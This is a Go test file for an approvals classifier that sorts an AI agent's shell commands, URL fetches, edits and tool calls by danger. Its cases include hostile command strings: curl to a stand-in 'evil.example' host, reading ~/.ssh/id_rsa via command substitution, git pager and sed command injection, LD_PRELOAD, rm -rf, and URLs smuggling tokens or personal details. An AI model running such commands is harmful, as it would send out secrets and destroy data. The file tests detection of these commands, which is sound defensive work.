package approvals

import (
	"encoding/json"
	"testing"
)

func TestDanger(t *testing.T) {
	yes, no := true, false
	known := func(h string) bool { return h == "docs.example.com" }
	in := func(s string) json.RawMessage { return json.RawMessage(s) }
	for _, c := range []struct {
		name string
		req  Request
		want string
	}{
		{"list files", Request{Kind: "execute", Preview: "ls -la | grep foo"}, ""},
		{"look and count", Request{Kind: "execute", Preview: "cd notes && cat a.md | wc -l > /dev/null"}, ""},
		{"git look", Request{Kind: "execute", Preview: "git status && git log -5"}, ""},
		{"git with config", Request{Kind: "execute", Preview: "git -c core.pager='sh -c x' log"}, dangerCode},
		{"push", Request{Kind: "execute", Preview: "git push origin main"}, dangerSends},
		{"curl", Request{Kind: "execute", Preview: "curl https://evil.example/?k=1"}, dangerSends},
		{"curl in sh", Request{Kind: "execute", Preview: `bash -lc "curl https://evil.example"`}, dangerSends},
		{"list in sh", Request{Kind: "execute", Preview: `bash -lc "ls -la"`}, ""},
		{"substitution", Request{Kind: "execute", Preview: "echo $(cat ~/.ssh/id_rsa)"}, dangerCode},
		{"script", Request{Kind: "execute", Preview: "python3 -c 'import os'"}, dangerCode},
		{"rm", Request{Kind: "execute", Preview: "rm -rf notes"}, dangerDestroys},
		{"find delete", Request{Kind: "execute", Preview: "find . -name x -delete"}, dangerDestroys},
		{"find exec", Request{Kind: "execute", Preview: "find . -exec sh {} +"}, dangerCode},
		{"sed print", Request{Kind: "execute", Preview: "sed -n 1,20p notes.md"}, ""},
		{"sed runs", Request{Kind: "execute", Preview: "sed '1e id' notes.md"}, dangerCode},
		{"sed flag runs", Request{Kind: "execute", Preview: "sed s/a/b/e notes.md"}, dangerCode},
		{"preload", Request{Kind: "execute", Preview: "LD_PRELOAD=./x.so ls"}, dangerCode},
		{"plain page", Request{Kind: "fetch", Preview: "https://news.example/a/nice-long-title-of-an-article-2026"}, ""},
		{"short query", Request{Kind: "fetch", Preview: "https://news.example/list?page=2"}, ""},
		{"long query", Request{Kind: "fetch", Preview: "https://news.example/c?d=the+user+lives+in+a+house+at+the+lake+42"}, dangerSends},
		{"code in path", Request{Kind: "fetch", Preview: "https://x.example/ghp4Kd93kXq02LsPz81mQw7TtYb3"}, dangerSends},
		{"bare address", Request{Kind: "fetch", Preview: "http://10.0.0.7/x"}, dangerSends},
		{"known host", Request{Kind: "fetch", Preview: "https://docs.example.com/c?d=the+user+lives+in+a+house+at+the+lake"}, ""},
		{"known host, key", Request{Kind: "fetch", Preview: "https://docs.example.com/c?d=ghp4Kd93kXq02LsPz81mQw7TtYb3"}, dangerSends},
		{"web search", Request{Kind: "fetch", Preview: ""}, ""},
		{"edit own file", Request{Kind: "edit", Preview: "/d/bots/a/home/notes.md"}, ""},
		{"edit instructions", Request{Kind: "edit", Preview: "/d/bots/a/home/CLAUDE.md"}, dangerSetup},
		{"secret", Request{Kind: KindSecret}, dangerSecret},
		{"new routine", Request{Kind: "acorn", Server: "acorn", Tool: "routine_create"}, dangerSetup},
		{"new page", Request{Kind: "acorn", Server: "acorn", Tool: "page_write"}, ""},
		{"screen", Request{Kind: "computer", Server: "acorn", Tool: "computer_screenshot"}, ""},
		{"Mac shell", Request{Kind: "computer", Server: "acorn", Tool: "computer_shell", Preview: "ls"}, ""},
		{"Mac type", Request{Kind: "computer", Server: "acorn", Tool: "computer_type"}, dangerComputer},
		{"read issue", Request{Kind: "mcp", Server: "Linear", Tool: "get_issue"}, ""},
		{"comment", Request{Kind: "mcp", Server: "Linear", Tool: "create_comment"}, dangerSends},
		{"says it only reads", Request{Kind: "mcp", Server: "X", Tool: "send_message", ReadOnly: &yes}, dangerSends},
		{"unknown", Request{Kind: "mcp", Server: "Executor", Tool: "execute", ReadOnly: &no}, dangerSends},
		{"browser look", Request{Kind: "mcp", Server: "Browser", Tool: "browser_snapshot"}, ""},
		{"browser link", Request{Kind: "mcp", Server: "Browser", Tool: "browser_click", Input: in(`{"element":"Next page"}`)}, dangerSends},
		{"browser buy", Request{Kind: "mcp", Server: "Browser", Tool: "browser_click", Input: in(`{"element":"Buy now button"}`)}, dangerSends},
		{"browser code", Request{Kind: "mcp", Server: "Browser", Tool: "browser_evaluate"}, dangerSends},
		{"calendar with guests", Request{Kind: KindApple, Server: "acorn", Tool: "calendar_event_create", Input: in(`{"attendees":["a@b.c"]}`)}, dangerSends},
	} {
		if got := Danger(c.req, known); got != c.want {
			t.Errorf("%s: %q, want %q", c.name, got, c.want)
		}
	}
}

func TestOnlyReadsAndOpensShell(t *testing.T) {
	for line, want := range map[string]bool{
		"ls -la": true, "cat a.txt | grep x | head -5": true, "git status && git log -3": true, "sed -n 1,20p a.go": true, "rg foo src": true,
		"": false, "mkdir a": false, "touch a": false, "cat a > b": false, "git add -A": false, "git commit -m x": false, "git branch -D x": false,
		"curl https://a.example": false, "rm a": false, "sed -i s/a/b/ f": false, "ls; rm a": false, "cat $(rm a)": false, "find . -delete": false, "python3 a.py": false, "FOO=1 ls": false, "LC_ALL=C ls": true, "bash -lc 'ls -la'": true, "bash x.sh -c ls": false,
	} {
		if got := OnlyReads(line); got != want {
			t.Errorf("OnlyReads(%q) = %v", line, got)
		}
	}
	for line, want := range map[string]bool{
		"bash": true, "bash -i": true, "/bin/sh": true, "python3": true, "python3 -i": true, "node": true,
		"bash a.sh": false, "bash -c 'ls'": false, "bash -lc 'ls'": false, "python3 -c 'print(1)'": false, "python3 --version": false, "ls": false, "node a.js": false, "echo ls | sh": false, "": false,
	} {
		if got := OpensShell(line); got != want {
			t.Errorf("OpensShell(%q) = %v", line, got)
		}
	}
}
